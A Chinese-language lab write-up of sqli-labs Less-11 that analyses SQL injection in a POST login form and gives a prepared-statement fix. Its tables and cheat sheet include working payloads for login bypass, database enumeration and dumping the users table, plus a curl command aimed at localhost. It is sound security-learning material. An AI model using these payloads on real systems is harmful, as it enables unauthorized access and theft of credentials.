# sqli-labs Less-11 Writeup

- 日期：2026-12-24
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8.8 · sqli-labs
- 类型：POST 登录表单字符型联合查询注入（单引号；原关卡标称 Error Based，PHP 8.4 下报错注入不可用，改用 UNION 直接回显）
- 状态：已完成

## 1. 一句话结论

本关把输入从 URL 的 `id` 换成了 POST 登录表单的 `uname`、`passwd` 两个字段（第 57 行两处都直接拼接进 SQL），但根因与其他关相同：仍是字符串拼接。闭合符是单引号 `'`，`admin' -- ` 可免密登录，`' union select ...` 可直接拖库；页面回显结果集前两列，属于回显型（更接近 Less-1/4），而不是 Less-8/9/10 的盲注。

## 2. 源码定位

页面接收：`POST /sqli-labs/Less-11/`，表单字段 `uname`、`passwd`（`method="post"`，没有 URL 参数）

关键代码：

```php
41  error_reporting(0);
44  if(isset($_POST['uname']) && isset($_POST['passwd']))
45  {
46      $uname=$_POST['uname'];
47      $passwd=$_POST['passwd'];
50      $fp=fopen('result.txt','a');
51      fwrite($fp,'User Name:'.$uname);
52      fwrite($fp,'Password:'.$passwd."\n");
53      fclose($fp);
57      @$sql="SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1";
58      $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
59      $row = mysqli_fetch_array($result);
61      if($row)
62      {
65          echo "<br>";
66          echo '<font color= "#FFFF00" font size = 4>';
68          echo '<font size="3" color="#0000ff">';
70          echo 'Your Login name:'. $row['username'];
72          echo 'Your Password:' .$row['password'];
77          echo '<img src="../images/flag.jpg"  />';
81      else
82      {
83          echo '<font color= "#0000ff" font size="3">';
85          print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
86          echo "</br>";
89          echo '<img src="../images/slap.jpg" />';
```

我的理解：

- 第 44 行只有 `$_POST['uname']` 和 `$_POST['passwd']` 都存在才执行 SQL，所以 GET 打开页面只有表单
- 第 57 行两个输入各自落在单引号字符串里（`username='$uname'`、`password='$passwd'`），闭合符是 `'`；`@` 只压紧跟的赋值那一句的 PHP 提示，管不到第 58 行的异常
- 第 58 行 `mysqli_query` 执行，第 59 行 `mysqli_fetch_array` 只取结果集第一行；第 61 行 `if($row)` 为真时第 70、72 行回显 `$row['username']`、`$row['password']`（第 1、2 列），所以 UNION 可以直接回显数据
- 第 85 行 `print_r(mysqli_error(...))` 没被注释，但出错时第 58 行已抛异常中止走不到，0 行时又返回空串，所以照样看不到报错
- 第 50~53 行把每次提交的账号密码明文追加进 Web 目录下的 `result.txt`，属于额外信息泄露
- 双注入点和之前相比并没有很大差异，并且更靠近联合查询（Less-1/4）

## 3. 复现步骤

> 本关特点：登录表单通过 **POST** 提交 `uname`、`passwd` 两个字段，第 57 行把两个输入直接拼进 `WHERE username='$uname' and password='$passwd'`，**两处都是注入点**；单引号闭合。
> 页面表现分三种：
> - 登录成功：200，回显 `Your Login name:<第1列>`、`Your Password:<第2列>`，底部 flag.jpg（1520 字节左右）
> - 合法 SQL 但 0 行：200，无回显，只有 slap.jpg（1435 字节）
> - SQL 语法/运行错误：500 断页（1305 字节，无 `</html>`），`mysqli_query` 抛异常中止
>
> 以下均已实测（本机 Apache/MariaDB，浏览器打开 `http://localhost/sqli-labs/Less-11/` 填表提交即可复现）。

| # | 目的 | uname | passwd | 页面回显 | 说明了什么 |
|---|---|---|---|---|---|
| 1 | 直接 GET 打开 | （不提交） | （不提交） | 200（1344 字节），只有表单 | `isset($_POST['uname'])` 为假，不执行 SQL；必须 POST 提交 |
| 2 | 错误密码 | `admin` | `wrong` | 200（1435 字节），无 `Your Login name`，只有 slap.jpg | SQL 合法但 0 行 → 走第 81 行 else；第 85 行 `print_r(mysqli_error())` 输出为空（无 SQL 错误） |
| 3 | 正确登录 | `admin` | `admin` | 200（1523 字节），`Your Login name:admin`、`Your Password:admin` | 第 70、72 行分别回显第 1、2 列（username、password） |
| 4 | 不存在的账号 | `1` | `1` | 200（1435 字节），未登录 | 0 行，同第 2 步 |
| 5 | 单引号 | `admin'` | `admin` | 500 断页（1305 字节） | 拼成 `username='admin''` → 语法错误，第 58 行 `mysqli_query` 抛 `mysqli_sql_exception`，脚本中止 |
| 6 | 双引号 | `admin"` | `admin` | 200（1435 字节），未登录 | 单引号模板里 `"` 只是普通字符，`username='admin"'` 查无此行；**不报错，也不是假阳性** |
| 7 | 闭合 + 注释免密 | `admin' -- ` | 任意（如 `1`） | 200（1523），`admin/admin` | `-- ` 把 `' and password='...' LIMIT 0,1` 整段注释掉，只凭用户名就登录成功 → 密码校验被绕过 |
| 8 | 井号注释 | `admin'#` | 任意 | 200（1523），`admin/admin` | `#` 在 MySQL 里直接注释到行尾，不需要空格，与 `-- ` 等效 |
| 9 | 恒真 | `' or 1=1 -- ` | `1` | 200（1521），`Dumb/Dumb` | WHERE 恒真；`LIMIT 0,1` 只取结果第一行，即 users 表第一条 Dumb |
| 10 | passwd 字段注入 | `admin` | `' or 1=1 -- ` | 200（1521），`Dumb/Dumb` | 第 57 行两个输入框都直接拼接，`passwd` 同样可注入 |
| 11 | 两字段都不写注释 | `admin' or '1'='1` | `' or '1'='1` | 200（1521），`Dumb/Dumb` | 拼成 `username='admin' or '1'='1' and password='' or '1'='1' LIMIT 0,1`；AND 优先但整体仍为真，结果还是取第一行 Dumb |
| 12 | UNION 探列数 | `' union select 1,2 -- ` | `1` | 200（1515），`Your Login name:1`、`Your Password:2` | union 执行成功并回显 1、2 → 结果集共 2 列，两列都会输出 |
| 13 | order by 2 | `' order by 2 -- ` | `1` | 200（1435），0 行 | 按第 2 列排序合法，不报错 |
| 14 | order by 3 | `' order by 3 -- ` | `1` | 500 断页 | 没有第 3 列 → `Unknown column '3' in 'order clause'`，确认 2 列 |
| 15 | 库名与版本 | `' union select database(),version() -- ` | `1` | `security` / `11.8.8-MariaDB-1 from Debian` | 两列直接回显任意表达式 |
| 16 | 当前用户 | `' union select user(),@@version_comment -- ` | `1` | `sqli@localhost` / MariaDB 注释串 | 数据库连接账号是 `sqli@localhost` |
| 17 | 枚举所有库 | `' union select 1,group_concat(schema_name) from information_schema.schemata -- ` | `1` | `information_schema,performance_schema,mysql,sys,challenges,security` | 用 `information_schema` 读库名，`group_concat` 合成一行 |
| 18 | 枚举表名 | `' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() -- ` | `1` | `emails,uagents,referers,users` | 限定 `table_schema=database()`，避免混进其他库同名表 |
| 19 | 枚举列名 | `' union select 1,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users' -- ` | `1` | `id,username,password` | users 表 3 个字段 |
| 20 | 一次拖全表 | `' union select group_concat(username),group_concat(password) from users -- ` | `1` | 第 1 列 13 个用户名，第 2 列 13 个密码（`Dumb,Angelina,Dummy,secure,...` / `Dumb,I-kill-you,p@ssword,...`，含 `admin/admin`） | 每次只取一行（LIMIT 0,1 + `mysqli_fetch_array`），所以用 `group_concat` 把 13 行压成一行，两列分别输出 |
| 21 | 尝试报错注入 | `' and updatexml(1,concat(0x7e,database()),1) -- ` | `1` | 500 断页，无 XPATH 文本 | 同 Less-5/8/9/10：异常在第 58 行抛出并中止，第 85 行走不到 → 报错注入不可用 |
| 22 | 附带日志 | 任意 | 任意 | `/var/www/html/sqli-labs/Less-11/result.txt` 追加明文 `User Name:...Password:...` | 第 50~53 行把每次提交的账号密码明文写入文件，属于额外信息泄露 |

## 4. 原理解释

1. 本关是 POST 表单、有两个输入框。第 44~57 行里，GET 打开页面为什么不执行 SQL？真正拼出的 SQL 模板是什么（写完整并标出闭合符）？为什么 `admin'` 是 500 而 `admin"` 只是“未登录”的 200？和第 4、6、10 关相比，本关有没有 `1'` 那种假阳性？
   答：本关是 POST 表单，第 44 行只有 `isset($_POST['uname']) && isset($_POST['passwd'])` 成立才执行 SQL；GET 打开页面没有 POST 字段，直接跳过。模板为 `SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1`，两个输入都在单引号字符串里，闭合符是 `'`，注释用 `-- `（带空格）或 `#`。`admin'` 拼成 `username='admin'' and ...`，单引号提前闭合导致尾部引号无法配对，语法错误，第 58 行 `mysqli_query` 抛异常中止 → 500 断页。`admin"` 中 `"` 在单引号字符串内只是普通字符，拼成 `username='admin"'`，是查无此用户 → 0 行、200 未登录显示 slap.jpg；本关没有 Less-4/6/10 的 `1'` 假阳性，因为 `username` 是字符串列按字符串比较，不像数字列 `id` 会把字符串开头数字隐式转成数字。`admin' -- ` 拼成 `WHERE username='admin' -- ' and password='1' LIMIT 0,1`，`-- ` 把模板的 `' and password='...'` 直到 `LIMIT 0,1` 全部注释掉，剩下 `username='admin'`，不再校验密码，所以 passwd 随便填都能登录 admin。
2. `' or 1=1 -- ` 回显的是 `Dumb/Dumb` 而不是 `admin/admin`，为什么？想回显 admin 该怎么做？两个字段都填 `admin' or '1'='1` 和 `' or '1'='1` 也没报错，结果仍是 Dumb，结合 AND 优先级和 `LIMIT 0,1` 解释。
   答：`' or 1=1 -- ` 拼成 `WHERE username='' or 1=1 -- ' and password='1' LIMIT 0,1`，`-- ` 把后面的密码条件和 `LIMIT 0,1` 一起注释掉，`1=1` 让 1~13 号所有用户都满足条件，MySQL 返回 13 行；但 PHP 第 59 行 `mysqli_fetch_array` 只取结果集第一行，无 `ORDER BY` 时按表中存储顺序（id 从小到大）返回，第一行是 id=1 的 `Dumb/Dumb`，所以看不到 admin。想回显 admin，就让 admin 成为第一个匹配：`' or username='admin' -- `（拼成 `WHERE username='' or username='admin'`，只有 admin 一行），或用 `' union select username,password from users where username='admin' -- ` 直接造出 admin 行。两个字段都填 `admin' or '1'='1` 和 `' or '1'='1` 时，模板各段拼成 `WHERE username='admin' or '1'='1' and password='' or '1'='1' LIMIT 0,1`，所有引号正好配平所以语法合法不报错；按 AND 优先于 OR 等同 `username='admin' OR ('1'='1' AND password='') OR '1'='1'`，中间恒假、最后一个 `'1'='1'` 对所有行恒真，结果仍是 13 行，`LIMIT 0,1` 取第一行 → `Dumb/Dumb`。
3. 本关页面有三种状态：成功（有 `Your Login name`/`Your Password` 两列回显）、0 行（200、无回显、只有 slap.jpg）、SQL 错误（500 断页）。为什么第 85 行 `print_r(mysqli_error(...))` 在 0 行时输出为空、在出错时又什么都看不到？“没有 `Your Login name`”一定能说明 SQL 出错了吗？
   答：500 断页是第 58 行 `mysqli_query` 抛 `mysqli_sql_exception` 中止，和之前 `updatexml` 同类（区别：`admin'` 是语法解析阶段报错，`updatexml` 是执行期函数报错，但都在第 58 行抛出未捕获异常，PHP 中止后 HTML 只渲染一半）。`admin/wrong` 那种 0 行不 500，是因为 SQL 合法、只是查不到行，走第 81 行 else；第 85 行 `print_r(mysqli_error(...))` 确实执行了，但没发生错误时 `mysqli_error` 返回空字符串，`print_r` 输出为空，所以页面看不到报错文本（不是不 echo）。因此“有没有 `Your Login name`”不能单独用来判断 SQL 是否出错，要分三步看：200 完整页（有 `</html>`）且有 `Your Login name` = 查询成功有行；200 完整页但无回显、只有 slap.jpg = SQL 合法但 0 行；500 断页（无 `</html>`、底部图片消失）= SQL 报错，第 58 行异常中止。
4. 第 85 行有 `print_r(mysqli_error(...))`，第 57 行还写了 `@$sql=`，为什么 `updatexml` 还是 500、看不到 XPATH 文本？`@` 能压住 `mysqli_sql_exception` 吗？`error_reporting(0)` 又起什么作用？这和 Less-5/8/9/10 报错注入不可用是不是同一套原因？
   答：第 57 行 `@$sql="..."` 只是把 `$uname`、`$passwd` 填进字符串，不访问数据库，不会产生 SQL 错误；`@` 是错误控制符，只压制紧跟它的那个表达式产生的 PHP warning/notice，该行只是字符串赋值，`@` 实际空转，而且 `@` 本来就压不住异常。真正执行 SQL 并抛异常的是第 58 行 `mysqli_query`（PHP 8.4 默认 `MYSQLI_REPORT_STRICT`，出错直接抛 `mysqli_sql_exception`）。第 41 行 `error_reporting(0)` 只控制 PHP 是否报告/显示错误，既不阻止异常抛出，也不能让脚本继续；未捕获的异常使脚本当场中止，页面只输出异常前的半截 HTML，所以 500 断页、报错文本看不到。第 85 行 `print_r(mysqli_error(...))` 在 `updatexml` 这条 payload（填进输入框的整串字符）下根本没执行到——第 58 行已中止；而 0 行情况（如 `admin/wrong`）第 85 行执行了但 `mysqli_error()` 无错误时返回空字符串，同样无输出。这与 Less-5/8/9/10 报错注入不可用是同一套原因。
5. 为什么 `' union select 1,2 -- ` 能直接把 1、2 回显出来（对应第 70、72 行取的是第几列）？Less-1 里要写 `-1'` 让原查询空掉，本关为什么不用 `-1` 也能让 UNION 结果排第一行？结合第 59 行 `mysqli_fetch_array` 和 `LIMIT 0,1` 说明为什么查表时要用 `group_concat`。
   答：第 70 行 echo `$row['username']`、第 72 行 echo `$row['password']`，`mysqli_fetch_array` 返回的关联数组键名来自第一条 SELECT 的列名 `username, password`，所以 `union select 1,2` 的第 1 列补进 `username`、第 2 列补进 `password`，页面就分别显示 1 和 2。Less-1 写 `-1'` 是为了让原查询 `id='-1'` 返回 0 行、union 行排第一；若写 `1' union ...` 原查询命中 Dumb 行，只取第一行便显示 Dumb。本关 uname 填 `'` 时 `username=''` 没有空用户名用户，原查询本来 0 行，union 行自排第一，所以不需要 `-1`；但若填 `admin' union select 1,2 -- `，原查询 admin 行排在前面，仍只显示 admin/admin。`' union select username,password from users -- ` 会返回原 0 行 + union 13 行共 13 行，但第 59 行 `mysqli_fetch_array` 只调用一次、只取第一行（本关没有 while 循环），所以只显示 Dumb/Dumb；用 `group_concat(username)`、`group_concat(password)` 把 13 行压成 1 行 2 列字符串，正好被单次取行取到并回显全表。
6. 对比 Less-1、Less-4、Less-8：本关在输入方式、注入点数量、回显内容、过滤强度上分别有什么异同？修复时为什么 `$uname` 和 `$passwd` 两个字段都要参数化，只修一个行不行？源码第 50~53 行写 `result.txt` 的做法有什么额外风险？
   答：对比 Less-1（GET 单参数、`id='$id'`、回显两列、无过滤）、Less-4（GET 单参数、`id=("$id")`、回显两列、无过滤）、Less-8（GET 单参数、不回显数据，只能布尔盲注，同样没有输入过滤，只是页面不回显查询结果）：本关是 POST 表单、两个注入点（uname 和 passwd 都直接拼进 SQL）、同样无过滤、结果集两列用第 70/72 行直接回显——和 Less-1/4 一样属于 UNION 回显型可打，不是 Less-8 的盲注型。修复必须把 `uname`、`passwd` 都做参数化（或更合理：按 username 参数化查出记录，再用 `password_verify()` 比对哈希密码），只修一个字段不行：若只参数化 uname、passwd 仍拼接，攻击者填 passwd=`' or 1=1 -- ` 使 SQL 变成 `WHERE username=? AND password='' or 1=1 -- '` 而恒真绕过登录（回显 Dumb/Dumb），填 `' or username='admin' -- ` 更可无密码登 admin；只要 SQL 里还剩一处用户输入拼接，整条语句就不安全。第 50~53 行 `result.txt` 在 `/var/www/html/sqli-labs/Less-11/` Web 根目录下、权限 644、明文追加每次提交的账号密码，可被直接下载，造成凭据/敏感信息泄露并有无限增长问题；应删掉这段日志（或移到 Web 根外、限 600、不记密码并轮转）。

## 5. 漏洞根因与修复

- 根因（一句话）：第 57 行 `$sql="SELECT username, password FROM users WHERE username='$uname' and password='$passwd' LIMIT 0,1";` 把两个用户输入直接拼进 SQL（字符串拼接而非预处理），闭合符是单引号。
- 修复：把第 57 行的字符串拼接换成 PDO 预处理，`uname` 和 `passwd` 各用一个 `?` 占位符（引号、`--+`、`#` 都不再需要）：

```php
$uname = $_POST['uname'];
$passwd = $_POST['passwd'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');
$pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

$stmt = $pdo->prepare('SELECT username, password FROM users WHERE username = ? AND password = ? LIMIT 1');
$stmt->execute([$uname, $passwd]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);
```

- 本关有 `uname`、`passwd` 两个输入，修复时只参数化其中一个行不行？源码第 50~53 行写 `result.txt` 有什么额外风险？
  我的回答：不可以，必须全部修复。只要 SQL 里还剩一处用户输入拼接，另一个字段仍可填 `' or 1=1 -- `（回显 Dumb/Dumb）或 `' or username='admin' -- ` 无密码登录；更合理的设计是只按 username 参数化查询记录，再用 `password_verify()` 比对哈希密码，数据库里也不该存明文密码。
  `result.txt` 位于 Web 根目录（`/var/www/html/sqli-labs/Less-11/`）、权限 644，明文追加每次提交的账号密码，任何人可直接下载，造成所有登录凭据/敏感信息泄露（还有文件无限增长问题）；生产环境应直接不写，或移到 Web 根外、限权 600、不记密码并轮转。

## 6. 收获与遗留问题

- 收获：理解了双注入点与单注入点的异同（本关是 POST 表单 + 两处拼接、2 列回显，属 UNION 回显型），也弄清了 `@`、`error_reporting(0)` 的作用范围——它们只压 PHP 报错显示、压不住异常；PHP 拼 SQL 字符串，MariaDB 解析/执行并报错，第 58 行 `mysqli_query` 收到错误抛异常中止；还学会了关联数组键名、参数化必须覆盖全部输入。
- 回看：报错注入在本环境不可用的完整链路（第 58 行异常中止 → 第 85 行走不到）、只修一个字段仍可被 `' or 1=1 -- ` 绕过的推演，还要多消化。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-11/`。两个输入框任填一处都可以，另一处随便填（下列默认 uname 注入、passwd 填 `1`）。

| 用途 | payload（填在 uname 里） |
|---|---|
| 判断闭合 | `admin'`（500）/ `admin' -- `（200 直接登录 admin）/ `admin"`（200 未登录，不报错） |
| 免密登录 admin | `admin' -- `（passwd 任意）或 `admin'#` |
| 恒真取首行 | `' or 1=1 -- ` → `Dumb/Dumb`；也可填在 passwd：`' or 1=1 -- ` |
| 不用注释的恒真 | uname `admin' or '1'='1` + passwd `' or '1'='1` → `Dumb/Dumb` |
| 探列数（回显位） | `' union select 1,2 -- `（回显 1、2） |
| 数结果列数 | `' order by 2 -- `（200）/ `' order by 3 -- `（500） |
| 库名与版本 | `' union select database(),version() -- ` |
| 当前 DB 账号 | `' union select user(),@@version_comment -- ` |
| 枚举所有库 | `' union select 1,group_concat(schema_name) from information_schema.schemata -- ` |
| 枚举表名 | `' union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() -- ` |
| 枚举列名 | `' union select 1,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users' -- ` |
| 一次拖全表 | `' union select group_concat(username),group_concat(password) from users -- ` |
| 查单条 admin | `' union select username,password from users where username='admin' -- ` |
| 报错注入（不可用） | `' and updatexml(1,concat(0x7e,database()),1) -- `（500 断页） |

发送方式（POST，不能用浏览器地址栏 GET）：

```bash
# curl 表单提交；参数里的空格由 --data-urlencode 编码，服务端解码成空格，-- 后才能被识别为注释
curl -s --data-urlencode "uname=' or 1=1 -- " --data-urlencode "passwd=1" \
  --data-urlencode "submit=Submit" http://localhost/sqli-labs/Less-11/ | grep -o "Your [^<]*"
```

> ⚠️ 坑：POST body 里的注释是 `-- `（带空格）或 `#`，不是 `--+`。虽然表单编码 `+` 也会被 PHP 解成空格，但用 curl `--data-urlencode` 传 `--+` 会把 `+` 编成 `%2B`，服务端收到字面 `+`，注释失效变 500。写 `-- `（让工具去编码空格）或直接用 `#` 最稳。
> ⚠️ 另一坑：第 50~53 行会把每次提交的 uname/passwd 明文追加进 `Less-11/result.txt`，做完实验该文件里会留下你所有 payload。

要点备忘：
- 闭合方式：`'` + `-- `（带空格）或 `#`；`uname`、`passwd` 两处都能注入，不是只靠 id
- ⚠️ 这关的坑：① POST 表单，GET 打开根本不执行 SQL；② `admin"` 是 200 未登录（单引号模板里 `"` 只是字符，不是假阳性）；`admin'` 才 500；③ 回显 `Dumb/Dumb` 是因为 `mysqli_fetch_array` 只取第一行 + 表首行 id=1，不是 admin；要 admin 用 `' or username='admin' -- ` 或 UNION；④ `@` 在 57 行赋值前压不住 58 行异常，第 85 行虽有 `print_r(mysqli_error(...))` 但出错时走不到、0 行时返回空串；⑤ 注释用 `-- ` 或 `#`，curl 传 `--+` 会二次编码成 `%2B` 失效；⑥ 两个字段必须都参数化，漏一个就能 `' or 1=1 -- ` 绕过；⑦ `result.txt` 明文记录所有提交的账号密码
- 页面判据：200 有 `Your Login name`/`Your Password` = 有行且回显两列；200 完整页但只有 slap.jpg = SQL 合法 0 行；500 断页（无 `</html>`、底部图片消失）= SQL 报错，第 58 行异常中止
